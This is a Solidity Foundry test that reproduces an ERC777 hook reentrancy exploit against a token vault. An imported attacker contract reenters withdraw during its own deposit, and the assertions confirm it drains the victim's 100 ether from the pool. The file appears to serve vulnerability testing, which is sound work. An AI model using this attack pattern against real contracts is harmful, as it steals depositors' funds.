// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {TokenVault} from "../src/TokenVault.sol";
import {MockERC777} from "../src/mocks/MockERC777.sol";
import {ERC777Attacker} from "../src/attacks/ERC777Attacker.sol";

/// @notice The attacker's `tokensToSend` hook reenters `withdraw` while its
///         own deposit transfer is still in flight; the stale snapshot write
///         then inflates its recorded balance and the pool drains.
contract ERC777HookReentrancyTest is Test {
    function test_HookReentrancyDrainsOtherDepositors() public {
        MockERC777 token = new MockERC777();
        TokenVault vault = new TokenVault(token);
        ERC777Attacker attacker = new ERC777Attacker(vault, token);

        address victim = makeAddr("victim");
        token.mint(victim, 100 ether);
        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(100 ether);
        vm.stopPrank();

        token.mint(address(attacker), 200 ether);
        attacker.approve();

        attacker.deposit(100 ether);
        attacker.drain();

        assertEq(token.balanceOf(address(vault)), 0, "pool not drained");
        assertEq(token.balanceOf(address(attacker)), 300 ether, "attacker did not double-pull");
        assertEq(vault.deposits(address(attacker)), 0, "attacker accounting not settled");
        assertEq(vault.deposits(address(victim)), 100 ether, "victim accounting untouched");
        assertGt(token.balanceOf(address(attacker)), 100 ether, "no theft beyond own deposit");
    }
}
